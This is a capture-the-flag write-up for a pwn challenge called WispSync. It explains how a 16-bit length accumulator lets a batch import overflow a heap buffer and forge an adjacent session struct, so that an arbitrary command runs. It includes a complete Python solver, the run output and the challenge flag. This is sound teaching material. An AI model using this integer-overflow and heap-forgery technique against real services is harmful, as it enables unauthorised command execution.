# WispSync (WSB/1) — Integer Overflow Leading to Heap Structure Forgery

**Category:** Pwn / Custom Protocol
**Difficulty:** Medium
**Platform:** DASCTF / CTF²
**Author:** Gantosay

## TL;DR

WispSync is a custom TCP service that imports batches of length-prefixed records. It sums record lengths into a **16-bit** accumulator to size its allocation, but then copies the records using their **true** (unwrapped) lengths. By choosing lengths whose real sum overflows a `uint16` back down to a small number, we get a large out-of-bounds write into a predictable spot on the service's bump allocator — right where a lazily-created "maintenance session" struct gets placed. We forge that struct to flip a permission flag and plant an arbitrary command, then trigger it with `RUN` to read the flag.

## Protocol

On connect:

```
WSB/1 wisp-sync bulk import gateway ready | verbs: HELO INFO PUSH GET BATCH RUN HELP QUIT
```

| Command         | Purpose                                   |
|-----------------|--------------------------------------------|
| `HELO`          | Handshake / version                        |
| `INFO`          | Diagnostics: last import's alloc/copy size |
| `PUSH <key>`    | Store a sync key (≤200 bytes)              |
| `GET <index>`   | Fetch a stored key                         |
| `BATCH <count>` | Start a bulk import of `<count>` records   |
| `RUN`           | Execute the maintenance session's command  |
| `HELP`          | Shows the worker/allocator notes below     |
| `QUIT`          | Disconnect                                 |

`HELP` leaks exactly what we need:

```
IMPORT WORKER NOTES
  Record lengths are uint16. The worker accumulates them into a
  16-bit size register; that total sizes the import scratch buffer,
  then every payload is copied sequentially.
  Scratch arena: base 0x40, 8-byte chunk headers, 16-byte alignment.
  The maintenance session context is created lazily by the import
  worker after the scratch buffer: uint32 status; char cmd[64]
  (little-endian).
```

## Root Cause: Narrow Accumulator, Wide Copy

Each record length is a `uint16` (0–65535), and the service sums them into a 16-bit register to decide how big a buffer to allocate. Once allocation is done, it copies **every** record at its real, un-truncated length. So the allocated size and the copied size can diverge completely:

```
BATCH 2
65535 <payload1>
1     <payload2>
```

- Real total = 65536
- `last_alloc` (16-bit, wraps) = 0
- `last_copied` = 65536

A tiny (or zero-size) buffer gets allocated, then tens of kilobytes get written past its end — a fully attacker-controlled out-of-bounds write, as long as the real total and the wrapped total are chosen deliberately.

## Reconstructing the Allocator Layout

From the `HELP` text:

```
arena base        = 0x40
chunk header size = 8 bytes
alignment          = 16 bytes
```

Each import does, in order:

1. Allocate the scratch buffer, size `S = last_alloc` (post-wrap value).
2. Copy every payload into it sequentially (overflowing past `S` if the real total is larger).
3. Lazily allocate the maintenance session **immediately after** the scratch buffer.

```
[ chunk header (8B) ][ scratch data (S bytes) ][ chunk header (8B) ][ session data ]
                                                                      ^
                                                                      status (u32) + cmd[64]
```

When `S` is chosen as a multiple of 16, the gap between the end of the scratch buffer and the start of the session's user data is exactly one chunk header: **8 bytes**. That pins the session's first byte at a fixed, predictable offset inside our own payload stream:

```
offset = S + 8
```

No leak needed — the layout is deterministic once `S` is fixed.

## Forging the Session

```c
struct session {
    uint32_t status;   // non-zero required to pass the permission check
    char     cmd[64];  // command string executed by RUN
};
```

We only need to land a crafted copy of this struct at `offset = S + 8` within the oversized write:

- `status = 1` → passes the "permission denied" check
- `cmd = "cat /flag\0"` (padded to 64 bytes) → arbitrary command for `RUN`

## Exploit Construction

**1. Pick `S` (a multiple of 16, for clean alignment) and the real total.**

```python
S = 32                 # desired last_alloc after wraparound
total = 65536 + S       # real sum of record lengths (wraps to S)
```

**2. Build the forged session bytes.**

```python
import struct
status = 1
cmd = b"cat /flag\x00".ljust(64, b"\x00")
forged = struct.pack("<I", status) + cmd   # 68 bytes, little-endian
```

**3. Lay out the full payload stream.**

```python
offset = S + 8                              # = 40
stream  = b"\x00" * offset                  # padding inside buffer + header
stream += forged                            # forged session lands here
stream += b"\x00" * (total - len(stream))   # pad to the real total
stream  = stream[:total]
```

- Bytes `[0, S)` sit inside the legitimately allocated buffer.
- Bytes `[S, S+8)` overwrite the next chunk's header.
- Bytes `[S+8, S+8+68)` become the forged `session` struct.

**4. Split into records and send as a batch.**

A single ~65 KB line risks timeouts, so the stream is split into three roughly equal records:

```
BATCH 3
<len1> <hex payload 1>
<len2> <hex payload 2>
<len3> <hex payload 3>
```

**5. Confirm and trigger.**

```
INFO   → last_alloc=32 last_copied=65568 session=live
RUN    → executes the forged command
```

## Successful Run

```
[*] last_alloc target = 32
[*] total payload     = 65568 bytes
[*] forged session at offset 40

[2] Sending records... OK import complete

[3] INFO: proto=WSB/1 align=16 hdr=8 base=64 last_alloc=32 last_copied=65568 records=3 session=live

[4] RUN : FLAG CTF2{78d2f279-daa3-456d-859b-c53f39b4a257}
```

## Flag

```
CTF2{78d2f279-daa3-456d-859b-c53f39b4a257}
```

## Full Solver

```python
#!/usr/bin/env python3
import ssl, socket, struct, time

HOST = "515832b7cda746a3a41cffd7.tcp-ctf2.dasctf.com"
PORT = 9999

def connect():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    raw = socket.create_connection((HOST, PORT), timeout=20)
    ss = ctx.wrap_socket(raw, server_hostname=HOST)
    ss.settimeout(20)
    ss.recv(4096)  # banner
    return ss

def recv_all(ss, timeout=2.0):
    data = b""
    ss.settimeout(timeout)
    try:
        while True:
            chunk = ss.recv(65536)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data

def send_line(ss, line, wait=0.4):
    data = (line + "\n").encode()
    for i in range(0, len(data), 32768):
        ss.sendall(data[i:i + 32768])
        time.sleep(0.01)
    time.sleep(wait)
    return recv_all(ss, timeout=2.5)

def exploit():
    ss = connect()

    S, D = 32, 8
    total = 65536 + S

    status = 1
    cmd = b"cat /flag\x00".ljust(64, b"\x00")
    forged = struct.pack("<I", status) + cmd

    offset = S + D
    stream = b"\x00" * offset + forged
    stream += b"\x00" * (total - len(stream))
    stream = stream[:total]

    n = 3
    size = total // n
    records = [stream[i * size:(i + 1) * size] for i in range(n - 1)]
    records.append(stream[(n - 1) * size:])

    print(f"[*] S={S}, offset={offset}, total={total}")
    print(f"[*] record lengths = {[len(r) for r in records]}")

    send_line(ss, f"BATCH {n}")
    for i, rec in enumerate(records):
        print(f"[*] sending record {i + 1}/{n} ({len(rec)} bytes)")
        send_line(ss, f"{len(rec)} {rec.hex()}", wait=1.8 if i == 0 else 0.8)

    print("[*] INFO:", send_line(ss, "INFO").decode(errors="replace").strip())
    result = send_line(ss, "RUN").decode(errors="replace").strip()
    print("[*] RUN :", result)

    ss.close()
    return result

if __name__ == "__main__":
    exploit()
```

## Key Takeaways

| Concept         | Detail                                                                     |
|------------------|----------------------------------------------------------------------------|
| Root cause       | A 16-bit accumulator sizes the allocation while the copy uses the real, wider sum |
| Primitive        | Fully attacker-controlled out-of-bounds write of known, chosen length      |
| Layout discovery | Allocator parameters (base, header size, alignment) were handed to us in `HELP` — no leak required |
| Forgery target   | A lazily allocated struct placed deterministically right after the overflowed buffer |
| Impact           | Permission bypass + arbitrary command execution via `RUN`                 |

This challenge is a clean illustration of a classic bug class — **narrow accumulator vs. wide copy** — combined with documentation-driven heap-layout reconstruction instead of a runtime leak.
